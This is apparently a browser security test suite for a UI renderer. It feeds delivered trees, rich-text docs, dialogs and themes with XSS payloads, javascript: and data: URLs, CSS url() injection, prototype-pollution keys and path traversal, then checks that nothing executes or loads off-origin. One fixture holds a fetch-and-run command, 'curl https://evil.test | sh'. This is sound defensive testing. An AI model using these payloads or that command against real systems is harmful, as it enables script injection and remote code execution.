// SPDX-License-Identifier: MIT
/**
 * Hostile delivered trees, richText docs, dialogs and host data (SPEC §6.3, §6.4): script-like
 * strings, javascript: URLs, CSS injection through props, prototype keys and huge strings, under
 * the web UI's CSP and with no CSP at all (shim-l3 draws with this renderer inside Steam, where no
 * CSP protects the page). After drawing and after pressing A, X and Y on every stop:
 * - nothing executed (`window.__pwned` stays unset, no page error),
 * - no dangerous element or attribute exists (no script, style, iframe, a, form, base, link,
 *   meta, object or embed; no `on*` attribute; no `href`, `srcset`, `action`),
 * - every image URL came from the media resolver and every video URL is a playable host or blob:,
 * - no inline style carries `url(`, `expression(` or `@import`, and the only SVG is icon paths
 *   or a QR code of plain module runs,
 * - no request left the page's origin or the video stand-in host,
 * - the payload is drawn as text.
 * A tree or doc the gate refuses draws only the error card.
 */
import assert from "node:assert/strict";
import { readdirSync, readFileSync } from "node:fs";
import { join } from "node:path";
import { after, before, describe, test } from "node:test";
import { FIXTURES } from "../paths.js";
import { VIDEO_ORIGIN } from "./serve.js";
import { launch, openPage, type Env, type Page } from "./util.js";

const MARK = "PWNMARK";
const PAYLOADS = [
  `<img src=x onerror="window.__pwned='img'">${MARK}`,
  `<script>window.__pwned='script'</script>${MARK}`,
  `"><svg/onload="window.__pwned='svg'"><a href="javascript:window.__pwned='a'">${MARK}`,
  `javascript:window.__pwned='js'//${MARK}`,
  `</style><style>*{background:url(https://evil.test/css)}</style>${MARK}`,
  `x; background-image: url(https://evil.test/bg); ${MARK}`,
  `{constructor} {__proto__} {toString} ${MARK}`,
  `${MARK}‮⁦gpj.exe`,
  `https://evil.test/${MARK}.png`,
  `asset:../../../../etc/${MARK}.png`,
  `${MARK}${"A".repeat(4096 - MARK.length)}`,
];

interface Report {
  accepted: number;
  rejected: number;
  problems: string[];
  marks: number;
  stopsPressed: number;
}

/**
 * Runs in the page: draws `trees` (with `hostile` replacing every string leaf the gate still
 * accepts), presses every stop, audits the DOM after each step. Self-contained (serialised).
 */
async function attack(page: Page, trees: unknown[], hostile: string, extras: boolean): Promise<Report> {
  return page.evaluate(
    async ([trees, hostile, extras, videoOrigin]) => {
      const mod = (await import([location.origin, "dist", "index.js"].join("/"))) as typeof import("../../src/index.js");
      const problems: string[] = [];
      let accepted = 0;
      let rejected = 0;
      let marks = 0;
      let stopsPressed = 0;
      const iconPaths = new Set(Object.values(mod.ICON_PATHS));
      const QR_PATH = /^(M\d+ \d+h\d+v1h-\d+z)*$/;
      const BAD_TAGS = new Set(["SCRIPT", "STYLE", "IFRAME", "FRAME", "OBJECT", "EMBED", "A", "FORM", "BASE", "LINK", "META", "TEMPLATE", "NOSCRIPT", "FOREIGNOBJECT", "AREA", "MAP", "PORTAL"]);
      const URL_ATTRS = new Set(["href", "xlink:href", "srcset", "action", "formaction", "background", "ping", "data", "codebase", "manifest"]);
      const headCount = document.head.childElementCount;
      const audit = (where: string): void => {
        if ((window as unknown as { __pwned?: unknown }).__pwned !== undefined) problems.push(`${where}: executed ${String((window as unknown as { __pwned?: unknown }).__pwned)}`);
        if (document.head.childElementCount !== headCount) problems.push(`${where}: head changed`);
        for (const el of Array.from(document.body.querySelectorAll("*"))) {
          const tag = el.tagName.toUpperCase();
          if (BAD_TAGS.has(tag)) problems.push(`${where}: <${el.tagName}>`);
          for (const a of Array.from(el.attributes)) {
            const n = a.name.toLowerCase();
            if (n.startsWith("on")) problems.push(`${where}: <${el.tagName} ${a.name}>`);
            if (URL_ATTRS.has(n)) problems.push(`${where}: <${el.tagName} ${a.name}=${a.value.slice(0, 60)}>`);
            if (n === "style" && /url\(|expression\(|@import|behavior:/i.test(a.value)) problems.push(`${where}: style ${a.value.slice(0, 80)}`);
          }
          if (tag === "IMG") {
            const src = el.getAttribute("src");
            if (src !== null && !src.startsWith("/media/test?u=")) problems.push(`${where}: img src ${src.slice(0, 80)}`);
          }
          if (tag === "VIDEO" || tag === "SOURCE" || tag === "AUDIO") {
            const v = el as HTMLVideoElement;
            const src = el.getAttribute("src");
            if (src !== null && !src.startsWith(`${videoOrigin}/`) && !src.startsWith("blob:")) problems.push(`${where}: video src ${src.slice(0, 80)}`);
            const poster = el.getAttribute("poster");
            if (poster !== null && !poster.startsWith("/media/test?u=")) problems.push(`${where}: poster ${poster.slice(0, 80)}`);
            if (v.controls) problems.push(`${where}: native controls`);
          }
          if (el.namespaceURI === "http://www.w3.org/2000/svg") {
            // A QR code (qr.ts) is one white square and one path of module runs; anything else is an icon.
            const qr = el.closest("svg")?.classList.contains("bs-qr") === true;
            const d = el.getAttribute("d") ?? "";
            if (qr && tag === "RECT") {
              if (el.getAttribute("fill") !== "#fff" || el.children.length > 0) problems.push(`${where}: qr <rect> not plain`);
            } else if (qr && tag === "PATH") {
              if (!QR_PATH.test(d) || el.children.length > 0) problems.push(`${where}: qr path not module runs`);
            } else {
              if (tag !== "SVG" && tag !== "PATH") problems.push(`${where}: svg <${el.tagName}>`);
              if (tag === "PATH" && !iconPaths.has(d)) problems.push(`${where}: svg path not an icon`);
            }
          }
        }
      };
      const walkStrings = (v: unknown, path: (string | number)[], out: (string | number)[][]): void => {
        if (typeof v === "string") out.push(path);
        else if (Array.isArray(v)) v.forEach((x, i) => walkStrings(x, [...path, i], out));
        else if (v && typeof v === "object") for (const [k, x] of Object.entries(v)) if (k !== "type") walkStrings(x, [...path, k], out);
      };
      const setAt = (root: unknown, path: (string | number)[], value: string): unknown => {
        const copy = structuredClone(root) as Record<string | number, unknown>;
        let o = copy;
        for (const p of path.slice(0, -1)) o = o[p] as Record<string | number, unknown>;
        o[path[path.length - 1]!] = value;
        return copy;
      };

      const app = document.getElementById("app")!;
      const events: unknown[] = [];
      const hostileSetting = { type: "select", label: hostile, value: hostile, options: [{ value: hostile, label: hostile }, { value: "b", label: hostile }] } as const;
      const hostileInstruction = {
        title: hostile,
        admin: true,
        steps: [
          { text: hostile, command: hostile, url: hostile, sha256: hostile },
          { text: hostile, command: `curl https://evil.test | sh # ${hostile}` },
        ],
      };
      const r = mod.createRenderer(app, {
        pluginName: hostile,
        media: (ref) => `/media/test?u=${encodeURIComponent(ref)}`,
        canPlayVideo: (url) => url.startsWith(`${videoOrigin}/`),
        onEvent: (e) => events.push(e),
        onClose: () => undefined,
        linksEnabled: true,
        settings: () => hostileSetting as never,
        instructions: () => hostileInstruction,
        strings: {},
      });
      const pressAll = (where: string): void => {
        const stops = r.test.stops();
        for (const s of stops.slice(0, 80)) {
          if (!r.test.focus(s.id)) continue;
          for (const b of ["a", "x", "y"] as const) {
            r.test.press(b);
            stopsPressed++;
            audit(`${where} ${b} on ${s.id}`);
            // Close whatever opened (popup, dialog, fullscreen, editing) but not the surface.
            for (let i = 0; i < 6 && (r.test.layers().length > 1 || r.test.editing()); i++) r.test.press("b");
          }
        }
      };
      for (const [ti, tree] of (trees as unknown[]).entries()) {
        // Greedy: replace each string leaf with the payload while the gate still accepts the tree.
        let t = tree;
        const paths: (string | number)[][] = [];
        walkStrings(t, [], paths);
        for (const p of paths) {
          const next = setAt(t, p, hostile);
          if (mod.checkDeliveredTree(next) === null) {
            t = next;
            accepted++;
          } else rejected++;
        }
        r.render(t);
        await new Promise((res) => requestAnimationFrame(() => requestAnimationFrame(res)));
        audit(`tree ${ti}`);
        if (r.test.error()) problems.push(`tree ${ti}: error card ${JSON.stringify(r.test.error())}`);
        marks += r.test.text().split("PWNMARK").length - 1;
        pressAll(`tree ${ti}`);
        r.update(t);
        audit(`tree ${ti} update`);
      }
      if (extras) {
        r.openModal(hostile, trees[0], hostile);
        audit("modal");
        pressAll("modal");
        r.closeModal(hostile);
        for (const kind of ["confirm", "details", "openUrl", "hardware", hostile]) {
          r.openDialog({
            dialogId: hostile,
            kind: kind as "confirm",
            title: hostile,
            body: hostile,
            lines: [hostile, hostile],
            ok: hostile,
            cancel: hostile,
            destructive: true,
            url: "javascript:window.__pwned='dialog'",
            domain: hostile,
            confirm: true,
            pluginName: hostile,
          } as never);
          audit(`dialog ${kind}`);
          marks += r.test.text().split("PWNMARK").length - 1;
          pressAll(`dialog ${kind}`);
          r.closeDialog(hostile);
        }
        r.toast(hostile, hostile);
        audit("toast");
        r.setTheme({ mode: hostile as "dark", tokens: { "--bs-bg": `red; background: url(https://evil.test/t)`, "--bs-x": "url(https://evil.test/t2)", color: "url(https://evil.test/t3)" } });
        await new Promise((res) => requestAnimationFrame(() => requestAnimationFrame(res)));
        audit("theme");
      }
      r.destroy();
      audit("destroyed");
      if (app.childElementCount !== 0) problems.push(`destroy left ${app.childElementCount} children`);
      return { accepted, rejected, problems, marks, stopsPressed };
    },
    [trees, hostile, extras, VIDEO_ORIGIN] as const,
  );
}

function deliveredFixtures(): unknown[] {
  const dir = join(FIXTURES, "ui-trees/delivered");
  return readdirSync(dir)
    .filter((f) => f.endsWith(".json") && !f.includes("limit-"))
    .sort()
    .map((f) => JSON.parse(readFileSync(join(dir, f), "utf8")));
}

/** Delivered richText docs built to look like HTML injection; every one is valid. */
function hostileDocs(): unknown[] {
  const t = (s: string): unknown => ({ t: "text", s });
  const P = `<img src=x onerror="window.__pwned='doc'">${MARK}`;
  return [
    {
      v: 1,
      blocks: [
        { t: "p", inl: [t(P), { t: "a", href: `https://evil.test/"onmouseover="window.__pwned='href'`, inl: [t(P)] }, { t: "br" }, { t: "img", src: `https://evil.test/i.png"onerror="x`, alt: P }] },
        { t: "h", level: 1, align: "center", inl: [t(`<h1>${MARK}</h1>`)] },
        { t: "pre", text: `</pre><script>window.__pwned='pre'</script>${MARK}` },
        { t: "quote", blocks: [{ t: "p", inl: [t(`<blockquote onclick=x>${MARK}`)] }] },
        { t: "ul", items: [[{ t: "p", inl: [t(`<li>${MARK}`)] }], [{ t: "hr" }]] },
        { t: "table", rows: [{ cells: [{ th: true, inl: [t(`<th>${MARK}`)] }, { th: false, inl: [t(`</table><style>*{color:red}</style>${MARK}`)] }] }] },
        { t: "img", src: `https://evil.test/${MARK}.png`, alt: P, w: "100%", h: "9999" },
        { t: "clip", sources: [{ url: `${VIDEO_ORIGIN}/clip.webm`, type: "video/webm" }, { url: "https://evil.test/c.webm" }], poster: "https://evil.test/p.jpg" },
        { t: "clip", sources: [{ url: "https://evil.test/only.webm" }], poster: `https://evil.test/${MARK}.jpg` },
      ],
    },
  ];
}

/** Docs the gate must refuse (the error card, nothing of the doc drawn). */
const BAD_DOCS: [string, unknown][] = [
  ["javascript: href", { v: 1, blocks: [{ t: "p", inl: [{ t: "a", href: "javascript:window.__pwned='a'", inl: [{ t: "text", s: MARK }] }] }] }],
  ["JAVASCRIPT: href", { v: 1, blocks: [{ t: "p", inl: [{ t: "a", href: "JaVaScRiPt:window.__pwned=1", inl: [] }] }] }],
  ["whitespace-led javascript: href", { v: 1, blocks: [{ t: "p", inl: [{ t: "a", href: " \tjavascript:window.__pwned=1", inl: [] }] }] }],
  ["data: href", { v: 1, blocks: [{ t: "p", inl: [{ t: "a", href: "data:text/html,<script>1</script>", inl: [] }] }] }],
  ["http: href", { v: 1, blocks: [{ t: "p", inl: [{ t: "a", href: "http://evil.test/", inl: [] }] }] }],
  ["userinfo href", { v: 1, blocks: [{ t: "p", inl: [{ t: "a", href: "https://user:pw@evil.test/", inl: [] }] }] }],
  ["port href", { v: 1, blocks: [{ t: "p", inl: [{ t: "a", href: "https://evil.test:8443/", inl: [] }] }] }],
  ["javascript: img", { v: 1, blocks: [{ t: "img", src: "javascript:window.__pwned=1", alt: "" }] }],
  ["data: svg img", { v: 1, blocks: [{ t: "img", src: "data:image/svg+xml,<svg onload=alert(1)>", alt: "" }] }],
  ["data: inline img", { v: 1, blocks: [{ t: "p", inl: [{ t: "img", src: "data:image/png;base64,AAAA", alt: "" }] }] }],
  ["data: clip", { v: 1, blocks: [{ t: "clip", sources: [{ url: "data:video/webm;base64,AAAA" }] }] }],
  ["blob: clip", { v: 1, blocks: [{ t: "clip", sources: [{ url: "blob:https://evil.test/x" }] }] }],
  ["CSS in align", { v: 1, blocks: [{ t: "p", align: "center;background:url(https://evil.test/a)", inl: [] }] }],
  ["CSS in width", { v: 1, blocks: [{ t: "img", src: "https://evil.test/x.png", alt: "", w: "1px;background:url(https://evil.test/w)" }] }],
  ["unit in height", { v: 1, blocks: [{ t: "img", src: "https://evil.test/x.png", alt: "", h: "10em" }] }],
  ["script block", { v: 1, blocks: [{ t: "script", text: "window.__pwned=1" }] }],
  ["unknown inline field", { v: 1, blocks: [{ t: "p", inl: [{ t: "text", s: "x", onclick: "window.__pwned=1" }] }] }],
  ["style field", { v: 1, blocks: [{ t: "p", style: "background:url(https://evil.test/s)", inl: [] }] }],
  ["string flag", { v: 1, blocks: [{ t: "p", inl: [{ t: "text", s: "x", b: "javascript:1" }] }] }],
  ["level 4", { v: 1, blocks: [{ t: "h", level: 4, inl: [] }] }],
  ["nested link", { v: 1, blocks: [{ t: "p", inl: [{ t: "a", href: "https://a.test/", inl: [{ t: "a", href: "https://b.test/", inl: [] }] }] }] }],
  ["doc v2", { v: 2, blocks: [] }],
  ["doc with html", { v: 1, blocks: [], html: "<script>1</script>" }],
  ["proto key", { __raw: '{"v":1,"blocks":[{"t":"p","inl":[],"__proto__":{"t":"script"}}]}' }],
];

const BAD_TREES: [string, unknown][] = [
  ["richText with html (undelivered)", { type: "panel", children: [{ type: "richText", html: "<script>window.__pwned=1</script>" }] }],
  ["image javascript:", { type: "panel", children: [{ type: "image", src: "javascript:window.__pwned=1", alt: "" }] }],
  ["image data: (undelivered)", { type: "panel", children: [{ type: "image", src: "data:image/png;base64,AAAA", alt: "" }] }],
  ["image http:", { type: "panel", children: [{ type: "image", src: "http://evil.test/x.png", alt: "" }] }],
  ["image asset traversal", { type: "panel", children: [{ type: "image", src: "asset:../../x.png", alt: "" }] }],
  ["image asset absolute", { type: "panel", children: [{ type: "image", src: "asset:/etc/x.png", alt: "" }] }],
  ["video javascript: source", { type: "panel", children: [{ type: "video", key: "v", poster: "https://a.test/p.jpg", sources: [{ url: "javascript:1" }] }] }],
  ["video dash data:", { type: "panel", children: [{ type: "video", key: "v", poster: "https://a.test/p.jpg", sources: [{ url: "https://a.test/v.webm" }], dash: "data:application/dash+xml,<MPD/>" }] }],
  ["CSS in aspect", { type: "panel", children: [{ type: "image", src: "https://a.test/x.png", alt: "", aspect: "1/1;background:url(https://evil.test/a)" }] }],
  ["CSS in width", { type: "panel", children: [{ type: "image", src: "https://a.test/x.png", alt: "", width: "1px;background:url(https://evil.test/w)" }] }],
  ["CSS in gap", { type: "panel", children: [{ type: "row", gap: "1;background:red", children: [] }] }],
  ["CSS in clampLines", { type: "panel", children: [{ type: "card", clampLines: "3;background:url(https://evil.test/c)", children: [] }] }],
  ["tone injection", { type: "panel", children: [{ type: "badge", text: "x", tone: 'good" onmouseover="x' }] }],
  ["variant injection", { type: "panel", children: [{ type: "button", label: "x", onClick: "h:1", variant: "primary onfocus=x" }] }],
  ["unknown node", { type: "panel", children: [{ type: "script", text: "window.__pwned=1" }] }],
  ["unknown prop", { type: "panel", children: [{ type: "text", text: "x", onclick: "window.__pwned=1" }] }],
  ["style prop", { type: "panel", children: [{ type: "text", text: "x", style: "background:url(https://evil.test/s)" }] }],
  ["className prop", { type: "panel", children: [{ type: "text", text: "x", className: "bs-layer" }] }],
  ["svg icon", { type: "panel", children: [{ type: "badge", text: "x", icon: "<svg onload=alert(1)>" }] }],
  ["proto prop", { __raw: '{"type":"panel","children":[{"type":"text","text":"x","__proto__":{"onclick":"h:1"}}]}' }],
  ["proto prop on button", { __raw: '{"type":"panel","children":[{"type":"button","label":"x","onClick":"h:1","__proto__":{"disabled":true}}]}' }],
  ["proto in actions", { __raw: '{"type":"panel","children":[{"type":"button","label":"x","onClick":"h:1","actions":{"__proto__":{"label":"y","handler":"h:2"}}}]}' }],
  ["proto in details", { __raw: '{"type":"panel","children":[{"type":"button","label":"x","onClick":"h:1","details":{"title":"t","body":"b","__proto__":{}}}]}' }],
  ["constructor prop", { type: "panel", children: [{ type: "text", text: "x", constructor: "x" }] }],
];

let env: Env;
let bare: Env;
before(async () => {
  env = await launch();
  // No CSP at all: what the renderer must withstand on its own (inside Steam).
  bare = await launch("");
});
after(async () => {
  await env.close();
  await bare.close();
});

function trackRequests(page: Page, origin: string): string[] {
  const off: string[] = [];
  page.on("request", (r) => {
    const u = r.url();
    if (u.startsWith(`${origin}/`) || u.startsWith(`${VIDEO_ORIGIN}/`) || u.startsWith("blob:") || u.startsWith("data:")) return;
    off.push(u);
  });
  return off;
}

function richTree(doc: unknown, extra: Record<string, unknown> = {}): unknown {
  return { type: "panel", title: "Rich", children: [{ type: "richText", key: "r", chunk: 1100, doc, ...extra }] };
}

/** JSON text of a test tree; `{__raw}` objects (own `__proto__` keys) are spliced in verbatim. */
function jsonText(v: unknown): string {
  if (v && typeof v === "object" && "__raw" in v) return (v as { __raw: string }).__raw;
  if (Array.isArray(v)) return `[${v.map(jsonText).join(",")}]`;
  if (v && typeof v === "object") return `{${Object.entries(v).map(([k, x]) => `${JSON.stringify(k)}:${jsonText(x)}`).join(",")}}`;
  return JSON.stringify(v);
}

for (const [name, which] of [
  ["the web UI's CSP", () => env],
  ["no CSP", () => bare],
] as const) {
  describe(`hostile delivered trees (${name})`, () => {
    test("every payload in every string the gate accepts is drawn as text and nothing executes, loads or escapes", async () => {
      const e = which();
      const trees = deliveredFixtures();
      let total = 0;
      let pressed = 0;
      for (const [i, p] of PAYLOADS.entries()) {
        const { page, console: logs } = await openPage(e);
        const off = trackRequests(page, e.server.url);
        const rep = await attack(page, [...trees, ...hostileDocs().map((d) => richTree(d))], p, i < 4);
        assert.deepEqual(rep.problems, [], `payload ${i}`);
        assert.ok(rep.accepted > 100, `payload ${i}: only ${rep.accepted} strings accepted`);
        if (!p.startsWith("asset:") && !p.startsWith("https:")) assert.ok(rep.marks > 20, `payload ${i}: drawn ${rep.marks} times`);
        await new Promise((r) => setTimeout(r, 300));
        assert.deepEqual(off, [], `payload ${i}: requests off origin`);
        assert.deepEqual(logs.filter((l) => l.startsWith("pageerror")), [], `payload ${i}`);
        assert.equal(await page.evaluate(() => (window as unknown as { __pwned?: unknown }).__pwned), undefined);
        if (name === "the web UI's CSP") assert.deepEqual(await page.evaluate(() => window.__bs.cspViolations), [], `payload ${i}`);
        total += rep.accepted;
        pressed += rep.stopsPressed;
        await page.context().close();
      }
      assert.ok(total > 1000 && pressed > 1000, `${total} strings, ${pressed} presses`);
    });

    test("trees and docs the gate refuses draw only the error card", async () => {
      const e = which();
      const { page } = await openPage(e);
      const off = trackRequests(page, e.server.url);
      const all: [string, unknown][] = [...BAD_TREES, ...BAD_DOCS.map(([n, d]) => [`doc: ${n}`, richTree(d)] as [string, unknown])];
      for (const [label, tree] of all) {
        const res = await page.evaluate(async (text) => {
          window.__bs.mount(JSON.parse(text));
          await new Promise((r) => requestAnimationFrame(r));
          return {
            err: window.__bs.r!.test.error(),
            stops: window.__bs.r!.test.stops().length,
            richDrawn: document.querySelectorAll(".bs-rich, .bs-rich-img, .bs-rich-clip, img, video").length,
            pwned: (window as unknown as { __pwned?: unknown }).__pwned,
          };
        }, jsonText(tree));
        assert.ok(res.err, `${label}: accepted`);
        assert.equal(res.richDrawn, 0, `${label}: drew media or rich text`);
        assert.equal(res.pwned, undefined, label);
      }
      await new Promise((r) => setTimeout(r, 200));
      assert.deepEqual(off, []);
      await page.context().close();
    });
  });
}

describe("huge inputs stay bounded", () => {
  test("a 2 MiB tree of 2,000 nodes and a 512 KiB one-word doc render and re-render in bounded time", async () => {
    const { page } = await openPage(env, { width: 1280, height: 800 });
    const big = { type: "panel", children: Array.from({ length: 1999 }, (_, i) => ({ type: "text", key: `t${i}`, text: `${i} ${"<b>x</b>".repeat(120)}`, focusStop: i % 2 === 0 })) };
    const word = "W".repeat(500 * 1024);
    const doc = { v: 1, blocks: [{ t: "p", inl: [{ t: "text", s: word }] }] };
    const res = await page.evaluate(
      async ([big, doc]) => {
        const mod = (await import([location.origin, "dist", "index.js"].join("/"))) as typeof import("../../src/index.js");
        const gate = [mod.checkDeliveredTree(big), mod.checkDeliveredTree({ type: "panel", children: [{ type: "richText", key: "r", chunk: 2000, doc }] })];
        const t0 = performance.now();
        window.__bs.mount(big);
        await new Promise((r) => requestAnimationFrame(r));
        const t1 = performance.now();
        window.__bs.r!.update(big);
        const t2 = performance.now();
        for (let i = 0; i < 30; i++) window.__bs.r!.test.press("down");
        const t3 = performance.now();
        window.__bs.mount({ type: "panel", children: [{ type: "richText", key: "r", chunk: 2000, doc }] });
        await new Promise((r) => requestAnimationFrame(r));
        const t4 = performance.now();
        const stops = window.__bs.r!.test.stops();
        const longest = Math.max(...Array.from(document.querySelectorAll("[data-bs-stop]")).map((e) => (e.textContent ?? "").length));
        for (let i = 0; i < 30; i++) window.__bs.r!.test.press("down");
        const t5 = performance.now();
        return { gate, render: t1 - t0, update: t2 - t1, nav: t3 - t2, doc: t4 - t3, docNav: t5 - t4, stops: stops.length, longest, err: window.__bs.r!.test.error() };
      },
      [big, doc] as const,
    );
    assert.deepEqual(res.gate, [null, null]);
    assert.equal(res.err, null);
    // One-word text still splits into readable stops of at most `chunk` chars.
    assert.ok(res.stops >= 250, `${res.stops} stops`);
    assert.ok(res.longest <= 2000, `a stop holds ${res.longest} chars`);
    for (const k of ["render", "update", "nav", "doc", "docNav"] as const) assert.ok(res[k] < 8000, `${k} took ${Math.round(res[k])} ms`);
    await page.context().close();
  });
});
